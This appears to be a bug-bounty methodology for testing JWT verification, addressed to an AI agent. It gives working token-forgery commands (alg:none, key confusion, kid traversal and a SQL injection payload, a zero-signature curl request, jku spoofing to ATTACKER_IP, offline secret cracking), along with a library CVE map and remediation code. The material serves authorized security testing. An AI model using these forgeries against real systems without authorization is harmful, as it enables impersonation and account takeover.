---
technology: JWT (JSON Web Tokens)
kind: bug-bounty-methodology
audience: ai-agent
version: 0.9
last-refresh: "2026-12-15"
source: "rewritten from HackTricks (pentesting-web/hacking-jwt-json-web-tokens.md), CC BY-NC 4.0, accessed 2026-11-12; supplement: KathanP19/HowToHunt (JWT/), GPL-3.0, accessed 2026-11-13; token-forgery-craft supplement 2026-11-19 verified against primary advisories (NVD/GHSA); supplement 7: TrustedSec (Keys to JWT Assessments, Aaron James), accessed 2026-12-03; supplement 8: Intigriti (Exploiting JWT vulnerabilities, Ayoub), accessed 2026-12-15; supplement 9: Vaadata (JWT vulnerabilities and best practices, Carte & Traoré), accessed 2026-12-15; supplement 10: research digest 2026-12-15, verified against primary advisories (NVD/GHSA/vendor); supplement 11: IBB disclosure + GHSA-q9hr-j4rf-8fjc (Argo CD audience bypass, farcaller), accessed 2026-12-15; supplement 12: aw-junaid/bug-bounty JWT methodology (MIT), accessed 2026-12-15"
provenance: "hybrid: corpus-grounded (1 ledger rows, internal coverage ledger) + HackTricks enrichment 2026-11-13; library-CVE / allowlist-bypass / CTF supplement 2026-11-19 (research-grounded, advisories cited in References); supplement 7 2026-12-03: key-source probe paths, JWT-Editor kid mechanics, confusion key-bytes hygiene, claims-as-pivots — rewritten from the TrustedSec JWT article (References), additions-only; supplement 8 2026-12-15: missing-signature two-segment variant, kid URL-fetch SSRF + NoSQL rungs, OSINT secret hunting, non-session token scope, informative-only reporting note — rewritten from the Intigriti JWT guide (References), additions-only; supplement 9 2026-12-15: RSA public-key recovery from signature pairs, revocation-lifecycle probes, jku kid-match mechanic, SecLists JWT wordlist name — rewritten from the Vaadata JWT guide (References), additions-only; supplement 10 2026-12-15: guard-bypass confusion variants (JWK-string, PEM-prefix, zero-key HMAC, header-driven alg), JWE PlainJWT bypass, JWKS cache probing, time-claim type confusion, token-in-URL leakage, b64=false DoS, IdP gotchas, jti/refresh probes, tooling updates — research-grounded, advisories cited in References, additions-only; supplement 11 2026-12-15: row-7 canonical Critical (Argo CD CVE-2023-22482) + severity branch, audience-less-token variant — rewritten from the disclosed IBB report + primary advisory, additions-only; supplement 12 2026-12-15: fast-jwt original confusion CVE (2023-48223, PKCS#1-PEM precondition), JWT_X509_Re-Signer Burp extension, Windows kid separators, target-derived secret mutations, claims-as-injection-source — rewritten from the aw-junaid JWT methodology (MIT; facts verified against primary advisories), additions-only"
---

Companion pages: [[jwt|JWT overview]] — the human introduction. Tool reference notes live in the separate tools vault (Vaults/tools); Appendix B maps each tool to the phase where it earns its keep.

---

# JWT Bug Bounty Methodology

**In scope:** JWTs (JWS compact serialization) wherever a target issues or verifies them — bearer headers, cookies, OAuth2/OIDC ID tokens, service-to-service tokens — and the verification code behind them. JWE (encrypted) tokens appear where noted.

**Out of scope:** the surrounding session/application logic (BOLA, mass assignment) — those follow the target framework's own methodology.

**Audience and rules:** an agent executing an authorized engagement. Every probe below is single-request and low-volume. Never brute-force a live endpoint; cracking happens offline. Forge claims for accounts you control until impact is proven; escalate a `sub` swap only as far as the program's rules allow.

**Goal invariant:** every attack in this file pursues one outcome — *the server accepts a payload you wrote*. You get there by breaking signature enforcement, guessing the signing secret, or steering key selection. Everything else is preparation.

### Where the money is (triage priority)

| Priority | Class | Typical shape | Typical severity |
|---|---|---|---|
| 1 | Signature not verified | Tampered payload + stale signature returns 200 | Critical |
| 2 | `alg` not pinned | `alg:none` accepted; RS256→HS256 confusion | Critical |
| 3 | Weak HMAC secret | HS256 secret from a wordlist, docs, or repo default | Critical |
| 4 | Registered claims unenforced | Expired/foreign-aud/foreign-iss token accepted | High |
| 5 | Key material from token headers | `jku`/`x5u`/`x5c`/embedded `jwk` trusted (CVE-2018-0114 class) | High–Critical |
| 6 | `kid` injection | Path traversal, SQLi, or command injection at key lookup | High–Critical |
| 7 | Cross-service relay | Token from client A of an IdP accepted by client B | High |

Phase 1 builds the token picture; Phase 2 is the payout matrix; Phase 3 tells you what secure code looks like (for report remediation); Phase 4 closes out.

---

## Phase 1 — Capture, scope, decode (always first)

Never attack a token you haven't read. Ten minutes of decoding picks which Phase 2 rows even apply.

### 1.1 Locate every token in traffic

JWTs hide in more places than the `Authorization` header. In the proxy, search all captured traffic (and JS bundles) with a regex for the base64url signature of a JWT header — `eyJ` starts the most common `{"alg":` encodings:

```
[= ]eyJ[A-Za-z0-9_-]*\.[A-Za-z0-9._-]*
```

Check: `Authorization: Bearer` headers, session cookies, custom headers (`X-Access-Token`, `X-Auth-Token`), query strings, and browser storage behind the SPA (`localStorage`/`sessionStorage` keys via the JS console or an attached debugger).

### 1.2 Scope which token actually gates authorization

Applications often carry several tokens; only one may matter. Take a user-specific request (profile, billing, settings) and strip headers/cookies **one at a time**, replaying after each removal. The token whose removal flips 200 → 401/403 is the target of every later phase. Record the exact request it authorizes — that's your replay vehicle.

### 1.3 Decode and build the token card

```bash
python3 jwt_tool.py "$TOKEN"          # prints header, payload, claim values, validity notes
```

Fill in one card per token — this table decides the whole engagement:

| Field | Why it matters |
|---|---|
| `alg` | HS* → Phase 2.4 cracking applies; RS*/ES* → 2.3/2.8; missing/`none` → 2.2 immediately |
| `kid` | Present → Phase 2.7 (file probe, traversal, SQLi, command injection) |
| `jku` / `x5u` / `x5c` / embedded `jwk` | Present → Phase 2.6 (verifier may fetch/adopt your key) |
| `iss` / `aud` | Identifies the issuing IdP; foreign-client signup → Phase 2.9 relay |
| `exp` − `iat` | Lifetime. >24h or absent → note it; enforcement tested in 2.5 |
| `sub`, `role`, `scope`, `tenant_id`, `groups` | The claims an authz decision reads — your forgery targets |

The payload is plaintext: treat every claim as recon (emails, internal IDs, tenant names, the IdP's hostname) before touching the signature.

### 1.4 Establish provenance and baseline

- **Provenance.** Find the first occurrence of the token in proxy history. First seen *from the client* suggests client-side minting — hunt the signing material in the JS bundle. First seen *from the server* is the normal case.
- **Baseline responses.** Replay the token intact, then with one flipped signature character. An error body (`Signature verification failed`, library-flavored 500) both proves verification happens and fingerprints the library; identical 200s mean no verification (go directly to Phase 2.1's tamper). A tool-driven alternative: `jwt_tool.py -M at -t <url> -rh "Authorization: Bearer $TOKEN"` runs the full playbook against the live endpoint and highlights anomalous responses.

**Deliverable:** the token card, the gating request, and the baseline error shape.

---

## Phase 2 — The token attack matrix

Run every captured token through every row that its card admits. The same matrix, aimed at a FastAPI verifier specifically (python-jose/PyJWT pitfalls, CVE history), is Phase 2 of [[fastapi-bug-bounty]] — worth a look when the stack is Python.

| # | Test | Action | Secure response | Finding if it fails |
|---|---|---|---|---|
| 1 | Signature enforcement | Flip 1–2 bytes of the signature segment, replay | 401 | 200 = payload is editable, stop here, escalate claims |
| 2 | Payload tamper, stale sig | Change `sub`/`role`, keep original signature | 401 | 200 = same as #1 |
| 3 | `alg:none` | `alg:none` + empty signature | 401 | 200 = unsigned tokens accepted |
| 4 | RS→HS confusion | Re-sign as HS256 with the public key as HMAC secret | 401 | 200 = verifier HMACs with public material |
| 5 | Weak HMAC secret | Offline crack (2.4) | — | Any hit = forge anything |
| 6 | Expired token | Valid-signature token past `exp`, replay | 401 | 200 = `exp` not enforced |
| 7 | Foreign `aud`/`iss` | Valid-signature token from another audience of the same IdP | 401 | 200 = claims not checked |
| 8 | Zero ECDSA signature | `r=s=0` raw signature (2.8) | 401 | 200 = no range check, forgery without any key |
| 9 | Header-supplied key | `jku`/`x5u` → your JWKS; embedded `jwk`/`x5c` (2.6) | fetch refused / 401 | Callback or 200 = verifier adopts attacker keys |
| 10 | `kid` abuse | Traversal / SQLi / command injection (2.7) | rejected | Known-content file, SQL error, or RCE |
| 11 | Cross-service relay | Token minted for client B of the IdP, replayed here | 401 | 200 = audience isolation broken |

Details and mechanics for the non-trivial rows:

### 2.1 Signature enforcement — the one-minute check

Tamper a claim you can observe (`sub` → your second account, or a display name), leave the signature untouched, and replay. Any difference from baseline (error body, changed response) means verification runs. Identical success means it doesn't — pick privileged-looking claims and proceed straight to reporting. Even when verification runs, read verbose error bodies: they often name the library and version (free fingerprint for Phase 3-style remediation wording).

### 2.2 `alg:none` and friends

Build the token with the third segment empty and `alg` set to `none` — and try case variants (`None`, `NONE`, `nOnE`) because some verifiers compare case-insensitively:

```bash
python3 jwt_tool.py "$TOKEN" -X a     # emits the alg:none variant for replay
```

If a library refuses to emit it, assemble by hand: `base64url(header).base64url(payload).` — trailing dot, nothing after.

### 2.3 RS256→HS256 confusion (CVE-2016-10555 family)

If the card says RS256 and the verifier doesn't pin algorithms, sign an HS256 token whose HMAC secret is the *public* key bytes — material you already have. Fetch it from the JWKS endpoint or peel it off the TLS certificate:

```bash
openssl s_client -connect api.example.com:443 </dev/null 2>/dev/null \
  | sed -n '/-----BEGIN/,/-----END/p' > chain.pem
openssl x509 -pubkey -in chain.pem -noout > pubkey.pem

python3 jwt_tool.py "$TOKEN" -X k -pk pubkey.pem -I -pc sub -pv admin
```

Replay. A 200 means the verifier accepted an HMAC keyed on public material — full forgery. The exact PEM representation matters (raw DER vs PEM text produce different HMAC keys); if one form fails, try the other before concluding the verifier is safe.

### 2.4 Crack the HMAC secret (offline only)

Any HS* token is a crackable hash. Dump it to a file and attack locally — never against the live endpoint:

```bash
echo "$TOKEN" > jwt.txt
python3 jwt_tool.py "$TOKEN" -C -d jwt.secrets.list      # CPU dictionary attack
hashcat -a 0 -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt \
        -r /usr/share/hashcat/rules/best64.rule          # GPU (newer hashcat ships the ruleset as best66.rule)
```

Before burning GPU time, collect free candidates: example/default secrets shipped in the project's docs, README, or `appsettings.json`-style config in the public repo are the first thing to try — a target still running on the published default is an instant Critical. A recovered secret also explains *future* tokens: re-sign anything with `-T`.

Corollary when you hold a file-read primitive: config + database leaks have been combined to *derive* a signing secret offline (key material from a config file, per-user values from the DB), then forge session tokens without ever knowing a password. If a leak exposes both, look for the derivation before declaring the signing key safe.

### 2.5 Registered-claim enforcement

- **`exp`** — if the token carries one, wait it out (or set your clock-forward check via a stored replay) and replay after expiry. Still-valid = never-expiring credential. `python3 jwt_tool.py "$TOKEN" -R` reads the timestamps and computes remaining lifetime.
- **`aud` / `iss`** — obtain a correctly-signed token from a *different* audience of the same issuer: register on another app served by the target's IdP, or use the IdP's own first-party token. Replay it at the target. A 200 means the verifier checks signatures but not who the token was for — on OIDC-consuming apps this is the whole tenant boundary.
- **`nbf`** — same shape with a future `nbf` if you can mint one.

### 2.6 Key material supplied by the token

The header can tell the verifier where to get a key — and some verifiers obey.

**`jku` (JWK Set URL) / `x5u` (X.509 URL):** generate your own keypair, host a JWKS/PEM containing your public key, and point the header at it:

```bash
openssl genrsa -out keypair.pem 2048
openssl rsa  -in keypair.pem -pubout -out publickey.crt
openssl pkcs8 -topk8 -nocrypt -in keypair.pem -out pkcs8.key
# serve a JWKS built from your public key at  http://ATTACKER_IP/jwks.json
python3 jwt_tool.py "$TOKEN" -X s        # spoofs jku to your hosted key set (set its location in jwtconf.ini)
```

Any HTTP hit on ATTACKER_IP proves the server fetches key material from token input (SSRF primitive on its own); a 200 on the re-signed token is full forgery. For a blind yes/no on fetch behavior, embed an out-of-band callback URL in `jku`/`x5u` before investing in the full setup.

**Embedded `jwk` header / `x5c` chain (CVE-2018-0114 class):** the key rides inside the token itself. Mint a fresh keypair, embed its public half in the header (`jwk` or `x5c`), sign with the private half — verifiers that adopt the embedded key accept the token.

### 2.7 `kid` — from key lookup to injection sink

`kid` selects the verification key, and it flows into file paths, SQL, and sometimes shells. Escalate in order:

1. **File probe.** `kid` of `key/12345` → request `/key/12345` and `/key/12345.pem` on the web root; the key may just be lying there.
2. **Traversal to known content.** Point `kid` at a file whose contents you know, then HMAC-sign with those contents as the secret — a Linux box's `/proc/sys/kernel/randomize_va_space` contains the single line `2`; an empty file (`/dev/null`) means signing with an empty secret:

```bash
python3 jwt_tool.py "$TOKEN" -I -hc kid -hv "../../dev/null" -S hs256 -p ""
```

3. **SQL injection** when `kid` indexes a key table — force a known secret into the lookup and sign with it:

```
kid: x' UNION SELECT 'attacker-chosen-secret';-- -
```

4. **Command injection** when `kid` reaches a shell (key conversion scripts, `openssl ...` one-liners) — a `;`-chained command can exfiltrate the real private key outright. This row is RCE; report immediately.

### 2.8 ES256/ES384/ES512 — the all-zero signature

ECDSA verification math accepts `r = s = 0` for *any* message unless the verifier range-checks both integers first (the CVE-2022-21449 "psychic signature" class). JWS uses the raw `r||s` encoding, so the forgery is just zero bytes: 64 for ES256 (86 `A` characters in base64url), 96/128 for ES384, 132/176 for ES512.

```bash
b64() { printf '%s' "$1" | base64 | tr '+/' '-_' | tr -d '='; }
H=$(b64 '{"alg":"ES256","typ":"JWT"}')
P=$(b64 '{"sub":"attacker@example.com","role":"admin","exp":9999999999}')
S=$(printf 'A%.0s' $(seq 1 86))
curl -s https://api.example.com/api/me -H "Authorization: Bearer $H.$P.$S"
```

No key needed at all — if accepted, every claim in `P` is yours. A correct verifier rejects it exactly like any bad signature.

### 2.9 Cross-service relay

If the target outsources token issuance (shared JWT service, IdP), register on *another client* of the same issuer using the same username/email, take the token it hands you, and replay it at the target. Acceptance means one issuer's tokens are good across all its clients — account spoofing at scale. (Check program scope before signing up anywhere third-party.) While there, probe replay protection: a `jti` claim drawn from a tiny ID space (four digits) wraps around — request 10,000 tokens and the first IDs recycle.

---

## Phase 3 — What secure verification looks like (code pairs)

For report remediation sections, and to sharpen your judgment of what a diff should say.

```python
# VULNERABLE (PyJWT-style) — algorithm taken from the token, claims unchecked
payload = jwt.decode(token, KEY)                    # alg from header; exp/aud/iss ignored

# SECURE — algorithm pinned, key typed correctly, claims required and verified
payload = jwt.decode(
    token,
    PUBLIC_KEY,                                     # asymmetric: public key, never a shared secret
    algorithms=["RS256"],                           # constant list — never the token's alg
    audience="api.example.com",
    issuer="https://auth.example.com",
    options={"require": ["exp", "iat", "sub"]},     # absent claims are a hard failure
)
```

```javascript
// VULNERABLE (Node jsonwebtoken-style)
const payload = jwt.verify(token, SECRET);          // HS256 default; nothing else enforced

// SECURE — pinned algorithm + explicit claim checks
const payload = jwt.verify(token, PUBLIC_KEY, {
  algorithms: ["RS256"],
  audience: "api.example.com",
  issuer: "https://auth.example.com",
});
```

The secure shape, regardless of language: (1) a hard-coded allowlist of algorithms, so header bytes cannot steer dispatch; (2) key material resolved from server configuration only — `jku`/`x5u`/`x5c`/embedded `jwk` never consulted, `kid` at most an index into a server-side keyring; (3) `exp` required and enforced, `aud`/`iss` matched against expected constants; (4) a rejected token fails closed with one generic error (no library fingerprints).

---

## Phase 4 — Reporting and closeout

- **Title the impact, not the technique.** "Forged admin token accepted by `GET /api/users` (unpinned algorithm + RS256→HS256 confusion)" — not "JWT vulnerability".
- **Evidence ladder:** unsigned/confused token for *your own* account first (proves acceptance); a `sub` swap to a second account you control (proves impersonation); stop there unless the program explicitly authorizes more. Include the exact forged token, the request, and both responses.
- **Severity anchors:** any signature/trust bypass that yields another identity — Critical. `exp` ignored on long-lived tokens — High. `aud`/`iss` unchecked on a single-tenant app — Medium/High depending on issuer reach. `jku` SSRF callback alone — Medium, but usually the preamble to a Critical.
- **Remediation:** point at the Phase 3 code pair and name the root cause class (unpinned algorithm, unenforced claim, header-supplied key, weak symmetric secret).

**Falsifiable closeout claims** — for each, record what you tried and where you stopped:

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The payload can be altered with acceptance | every tampered variant 401s (2.1–2.2) |
| Tokens can be minted without the private key | confusion, none, zero-sig, and header-key rows all fail (2.2–2.3, 2.6, 2.8) |
| The HMAC secret is recoverable | dictionary + default-secret passes come up empty (2.4) |
| Stale/foreign tokens are honored | expired and foreign-aud replays 401 (2.5, 2.9) |
| The verifier fetches keys from token input | no callback to ATTACKER_IP, embedded keys rejected (2.6) |

---

## Appendix A — Command quick reference

```bash
python3 jwt_tool.py "$TOKEN"                                   # decode + token card
python3 jwt_tool.py "$TOKEN" -T                                 # interactive tamper + re-sign
python3 jwt_tool.py "$TOKEN" -X a                               # alg:none variant
python3 jwt_tool.py "$TOKEN" -X k -pk public.pem -I -pc sub -pv admin   # RS->HS confusion
python3 jwt_tool.py "$TOKEN" -X s                               # jku -> your JWKS
python3 jwt_tool.py "$TOKEN" -I -hc kid -hv "../../dev/null" -S hs256 -p ""   # kid traversal
python3 jwt_tool.py "$TOKEN" -C -d jwt.secrets.list             # crack HMAC secret
python3 jwt_tool.py "$TOKEN" -R                                 # timestamps / remaining lifetime
python3 jwt_tool.py "$TOKEN" -V -pk public.pem                  # verify against a known key
python3 jwt_tool.py -M at -t https://api.example.com/api/me \
    -rh "Authorization: Bearer $TOKEN"                          # live playbook scan
hashcat -a 0 -m 16500 jwt.txt rockyou.txt -r rules/best64.rule  # GPU secret crack (offline)
myjwt "$TOKEN" --none-vulnerability                             # alg:none variant
```

## Appendix B — Tooling mapped to phases

- **jwt_tool** (tools vault: `cracker/jwt-tool`) — the workhorse. Phase 1 decode/token card (`-R` for timestamps), Phase 2 forgery (`-X a`/`-X k`/`-X s`, `-I -hc/-pc` claim rewrites, `-T` interactive), offline cracking (`-C -d`), and the live `-M at`/`-M pb` scans that replay the playbook through the real request pipeline with a response canary.
- **hashcat** (tools vault: `wireless/hashcat`) — Phase 2.4 only. `-m 16500` is the JWT-HS* mode; straight dictionary with a rules file is the standard first pass. Offline by definition.
- **myjwt** (tools vault: `exploitation/myjwt`) — a lighter CLI covering the same classics: decode (`--print`), `--none-vulnerability`, claim/header injection (`--add-payload`/`--add-header` + `--sign`), brute force, and kid/jku/x5u attack modes.
- **Burp Suite JWT Editor** (PortSwigger extension) — Phase 1 decode inside Repeater, key management (load the target's public key, register your own), and one-click versions of Phase 2: none-alg, HMAC key confusion, embedded JWK, and `jku`/`x5u` with an embedded out-of-band collaborator payload (the cleanest blind fetch probe).
- **SignSaboteur** (Burp extension) — launches the standard JWT attacks from Repeater; a good alternative when JWT Editor's key handling fights the target's format.
- **jwtlint** — offline static triage of a captured token: flags `alg:none`, confusion candidates, risky header parameters (`jku`/`x5u`/`jwk`/`x5c`), missing `exp`, and kid-injection patterns before you've sent anything.
- **jwt.io — caution.** The hosted debugger at jwt.io is a third-party website: every pasted token and its claims transit and rest on infrastructure you don't control, and tokens are bearer credentials — a pasted live token is a leaked session. Use it only for tokens you minted yourself; for target-issued tokens, decode locally (jwt_tool/myjwt/JWT Editor — all do the same base64url split) and keep production material out of browsers entirely.

## Supplement (2026-11-13) — rewritten from KathanP19/HowToHunt (JWT/), GPL-3.0, accessed 2026-11-13

Diff-first: the source's core playbook — token anatomy and registered claims, `alg:none` with case variants, RS→HS confusion, unchecked signatures, offline cracking (`hashcat -m 16500`, `jwt_tool -C`), kid traversal-to-`/dev/null`/SQLi/command-injection, `jku`/`jwk`/`x5u`/`x5c` key-steering, the `eyJ` proxy-history regex, `jwt_tool -M at` live scans — is all covered above. One operator delta survives.

**Empty payload when claims resist forgery.** With the HMAC secret cracked but the payload carrying values you cannot guess (a per-user UUID, a session-bound identifier), re-sign a token with an EMPTY payload object `{}` and replay it: verifiers that read claims defensively can fail open on missing values — identity falling back to a default or first-class account — and have accepted the empty token where no honestly forged claim would validate. Field-reported to yield privileged access more than once; it costs one request, so it belongs in the standard post-crack loop next to `-T` tampering.

## References

- RFC 7519 (JWT), RFC 7515 (JWS), RFC 7517 (JWK), RFC 7518 (JWA) — https://www.rfc-editor.org/rfc/rfc7519
- IANA registered-claim registry — https://www.iana.org/assignments/jwt/jwt.xhtml
- ticarpi jwt_tool attack methodology — https://github.com/ticarpi/jwt_tool/wiki/Attack-Methodology
- Neil Madden, "Psychic Signatures in Java" (CVE-2022-21449) — https://neilmadden.blog/2022/04/19/psychic-signatures-in-java/
- CVE-2016-10555 (node-jsonwebtoken algorithm confusion) — https://nvd.nist.gov/vuln/detail/CVE-2016-10555
- CVE-2018-0114 (embedded-key forgery, node-jose) — https://nvd.nist.gov/vuln/detail/CVE-2018-0114

## Supplement 2 (2026-11-19) — library-specific verification footguns and the CVE map

*Source: research pass 2026-11-19, every CVE re-verified against its NVD record or GitHub Security Advisory (links in the extended References below). Extends the Phase 2 matrix and Phase 3 remediation. Nothing above was rewritten — this maps the library-agnostic matrix onto the concrete library bugs that make each row actually land.*

The Phase 2 matrix is deliberately library-agnostic: it describes *what* to send. This supplement answers *which verifier will accept it, and why* — because the same `alg:none` or RS→HS token lands against one library's default and bounces off another's. Fingerprint the verifier first (Phase 1.4 baseline), then jump to its subsection. Every row here is a published CVE, not a theoretical shape — a version-matched target *is* the finding.

### 2.10 Fingerprint the verifier from its error strings

Before picking a library-specific bug, confirm which library is behind the 401/500. Send a token with a flipped signature byte and read the raw error (or the wrapped `detail`); the wording is a near-unique tell. Corroborate two or three before asserting — custom handlers rewrite messages.

| Library | Signature-fail wording | Expired wording | Structural-fail wording |
|---|---|---|---|
| PyJWT (Python) | `Signature verification failed` | `Signature has expired` (`ExpiredSignatureError`) | `Not enough segments`, `Invalid crypto padding` |
| python-jose (Python) | `Signature verification failed.` (trailing period), `JWTError` | `Signature has expired.` | `Not enough segments`, `jose.exceptions.JWSError` |
| jsonwebtoken (Node) | `invalid signature` | `jwt expired` | `jwt malformed`, `invalid algorithm`, `jwt audience invalid` |
| golang-jwt (Go) | `token signature is invalid` | `token is expired` / `token has invalid claims` | `token contains an invalid number of segments` |
| firebase/php-jwt (PHP) | `Signature verification failed` | `Expired token` | `Wrong number of segments`, `UnexpectedValueException` |
| ruby-jwt (Ruby) | `Signature verification failed` (`JWT::VerificationError`) | `Signature has expired` (`JWT::ExpiredSignature`) | `Not enough or too many segments` |

A leaked raw exception or stack fragment is a separate information-disclosure finding — capture it verbatim before it is patched.

### 2.11 python-jose — the most dangerous default in the ecosystem

`jose.jwt.decode(token, key)` defaults to **`algorithms=None`, which performs no allowlist check at all** — the verifier dispatches on the token's own `alg` header. That single default re-enables the entire confusion family (rows 3–4) unless the app passes an explicit list. The project has been dormant since May 2025; the critical confusion bug below has **no fixed release**.

| CVE | Affected | Bug (attacker view) | Fix |
|---|---|---|---|
| CVE-2024-33663 (CVSS 6.4–8.1) | ≤ 3.3.0 | Algorithm confusion via ECDSA/DER key formats; the HMAC-secret guard misses DER-encoded public keys | 3.4.0 (**incomplete**) |
| CVE-2024-33664 (CVSS 5.3) | ≤ 3.3.0 | "JWT bomb": a crafted JWE with a high compression ratio exhausts memory/CPU during `decode()` — single token, no auth | 3.4.0 |
| CVE-2026-85394 (CVSS 9.1 / 9.3 v4) | ≤ 3.5.0 (**no fix exists**) | Named follow-up to 2024-33663: the guard `is_pem_format(key) or is_ssh_key(key)` rejects PEM/SSH armor but **not raw DER** public-key bytes. If the server feeds its public key to `decode()` as raw DER and `algorithms` is unrestricted or mixes RS+HS, forge HS256 tokens signed with the public key | none — migrate off |

Concretely, when the card says python-jose and RS256: get the public key (Phase 2.6 acquisition order), then try the confusion both ways — PEM-text secret *and* raw-DER secret — because 2026-85394 specifically lives on the DER path the 2024 fix left open. The remediation to cite is Red Hat's: pass an explicit **asymmetric-only** allowlist (`algorithms=["RS256"]`, HMAC excluded); never rely on `algorithms=None`. Any python-jose deployment that mixes HS+RS in its allowlist, or omits it, is a finding regardless of version — there is nothing to patch to.

### 2.12 PyJWT — the guard everyone trusts, and its 2026 cluster

PyJWT is the library the FastAPI docs (and this guide's Phase 3) recommend over python-jose — but its confusion guard is `is_pem_format()`, and that guard has been bypassed repeatedly. PyJWT *does* require an explicit `algorithms=[...]` (it raises if omitted), so the pure misconfigured-allowlist path (HS+RS both listed) is the first thing to check; the CVEs below defeat the guard even when the allowlist looks careful.

| CVE | Affected | Bug (attacker view) | Fix |
|---|---|---|---|
| CVE-2022-29217 (CVSS 7.5) | ≥ 1.5.0, < 2.4.0 | "Key confusion through non-blocklisted public key formats" — the original guard missed formats, letting a public key ride in as the HMAC secret | 2.4.0 |
| CVE-2024-53861 (CVSS 2.2–7.5, disputed) | 2.10.0 | `iss` compared with a **substring** test — `iss:"abc"` passes a check against `"_abc_"`. Signature still must validate, so it is an issuer-scoping weakness, not a standalone bypass | 2.10.1 |
| CVE-2026-32597 | < 2.12.0 | Unknown `crit` header extensions accepted (RFC 7515 violation) — a `crit` the verifier should reject is ignored | 2.12.0 |
| CVE-2026-101918 | < 2.15.0 | Deeply nested-JSON token payload → `RecursionError` → HTTP 500; one request is a request-level DoS | 2.15.0 |
| CVE-2026-102268 (CVSS 9.1) | < 2.14.0 | `is_pem_format()` misses PEM variants the `cryptography` loader still accepts — a **mutated** public-key PEM passed as raw bytes bypasses the 2022-29217 guard and becomes the HMAC secret | 2.14.0 |
| CVE-2026-102271 | < 2.15.0 | DER-key variant of the same guard bypass | 2.15.0 |

The mutated-PEM forms that defeat `is_pem_format()` (GHSA-ffc3-869f-jxw9): marker-adjacent whitespace/indentation, bare-CR (`\r`) line terminators, or every line folded onto one. `cryptography.load_pem_public_key()` accepts the identical bytes the guard rejected. Preconditions: the verification key is passed as raw bytes on the non-`PyJWK` path, `cryptography` is installed, and the allowlist mixes HS + an asymmetric alg. These forms **arise naturally** from an indented YAML/JSON config block, a single-line env var, or CR/LF round-trips through config tooling — so a target that loads its public key from config is a realistic candidate, not a lab-only one. Safe remediation floor: **PyJWT ≥ 2.15.0**, asymmetric-only allowlist.

### 2.13 Node `jsonwebtoken` (Auth0) — defaults that fall open

The classic Node verifier. Three CVEs cluster at **≤ 8.5.1, all fixed in 9.0.0**, which is also the release that started requiring `KeyObject`/PEM typing and rejecting ambiguous key material:

| CVE | Bug (attacker view) | Notes |
|---|---|---|
| CVE-2015-9235 / CVE-2016-10555 | Original RS256→HS256 confusion: `verify()` with a public key as `secretOrPublicKey` and no `algorithms` option HMACs with the public key | the canonical alg-confusion bug; row 4 of the matrix |
| CVE-2022-23540 (CVSS 6.4–7.6) | `verify()` with no `algorithms` option **falls back to accepting `none`** / unrestricted algs — signature validation bypass | row 3; check whether the app passes `algorithms` |
| CVE-2022-23541 (CVSS 5.0–6.3) | Insecure `secretOrPublicKey` / key-retrieval type handling → RSA↔HMAC forgeable tokens | row 4, triggered through a `KeyObject` type confusion |
| CVE-2022-23529 | Improper input validation of `secretOrPublicKey`: a crafted/forced value can crash the verify path (DoS) | needs attacker influence over the key argument |

Test posture: if fingerprinting says `jsonwebtoken` and the version predates 9.0.0 (leaked in a source map, `package-lock.json`, or an error stack), the `none`-fallback and confusion rows are both live. On ≥ 9.0.0 the library enforces typed keys and an explicit `algorithms` list, so pivot to misconfiguration (does the app itself pass `algorithms: ["none"]` or both HS+RS?).

### 2.14 golang-jwt / jwt-go — the audience array and the dot bomb

The original `dgrijalva/jwt-go` is abandoned; the maintained fork is `golang-jwt/jwt`. Two distinct finds:

| CVE | Affected | Bug (attacker view) | Fix |
|---|---|---|---|
| CVE-2020-26160 (CVSS 5.0–7.5) | `dgrijalva/jwt-go` < 4.0.0-preview1 | `aud` **array** type confusion: when `aud` is a `[]string` (not a scalar) and `MapClaims.VerifyAudience` runs with `req=false`, audience verification is **skipped entirely** — a token for any audience passes | migrate to `golang-jwt` 3.2.1+ |
| CVE-2025-30204 (CVSS medium–high) | golang-jwt < 4.5.2 and < 5.2.2 | Excessive memory allocation while splitting a token header: an `Authorization` header stuffed with period (`.`) characters allocates proportional to its length — unauthenticated memory DoS | 4.5.2 / 5.2.2 |

The `aud`-array bug is the Go-specific flavor of matrix row 7 (foreign `aud`): if the target is a Go service that lacks its own audience check and relies on the library default, a token minted with `aud` as a one-element array can slip the check. The dot-bomb (2025-30204) is a single-request probe — send a long run of dots in the token position and watch latency/memory, then stop.

### 2.15 firebase/php-jwt and ruby-jwt — kid confusion and the empty key

| Library | CVE | Bug (attacker view) | Fix |
|---|---|---|---|
| firebase/php-jwt | CVE-2021-46743 (CVSS 9.1) | `kid` key/algorithm **type confusion**: when a `$keys` key-ring holds mixed key types (an RS public key and an HS secret), a `kid` selecting the HMAC entry lets an RS→HS confusion token validate — the library picked the key but not the matching algorithm | 6.0.0 |
| firebase/php-jwt | GHSA-h533-5v22-8vcp (2024) | `"none"` algorithm treated as valid on tokens in older releases — matrix row 3 straight through | upgrade |
| ruby-jwt | CVE-2026-45363 (CVSS 7.4–9.1, disputed) | HS256 verification **accepts a token signed with an empty key** — the library's own `/dev/null`-equivalent, no file-read primitive needed | 2.10.3 / 3.2.0 |

The ruby-jwt empty-key bug is the library-level twin of the Phase 2.7 traversal-to-`/dev/null` trick: where 2.7 *forces* an empty secret via a path, CVE-2026-45363 means an empty-key HMAC is accepted outright on vulnerable versions. Sign with `""` as the HS256 secret and replay. The php-jwt `kid` row is why Phase 2.7's `kid` escalation pays off even without traversal — a mixed key-ring plus an attacker-chosen `kid` is confusion by key *selection*.

### 2.16 Algorithm-allowlist bypass craft (when a list exists but still loses)

An `algorithms=[...]` list is necessary but not sufficient. The ways a present allowlist still falls:

- **Case and whitespace on `none`.** Even a `none`-blocking check can miss `None`/`NONE`/`nOnE` (Phase 2.2) or ` none` with leading space if the comparison is naïve. RFC alg names are case-sensitive; a case-insensitive *reject* list that normalizes wrong, or a case-sensitive *accept* list the library then lowercases, both leak.
- **HS and RS in the same list.** The most common real bug: `algorithms=["RS256","HS256"]` (copy-pasted "support everything"). The RS→HS confusion of rows 4 / 2.3 works *because* HS256 is allowed — the list is honored and the token still forges. Any allowlist mixing symmetric and asymmetric families is a finding on its own; report it even before you land the forged token.
- **Substring / type-confused matching.** If the "allowlist" is a string, not a list (`if alg in "RS256"`), substrings (`"RS2"`, `"S2"`) match — the issuer-substring class (CVE-2024-53861) applied to `alg`.
- **`crit` header smuggling.** A verifier that ignores unknown `crit` extensions (CVE-2026-32597) can be steered by extensions it was required to reject — probe any header param the token carries that you do not recognize.
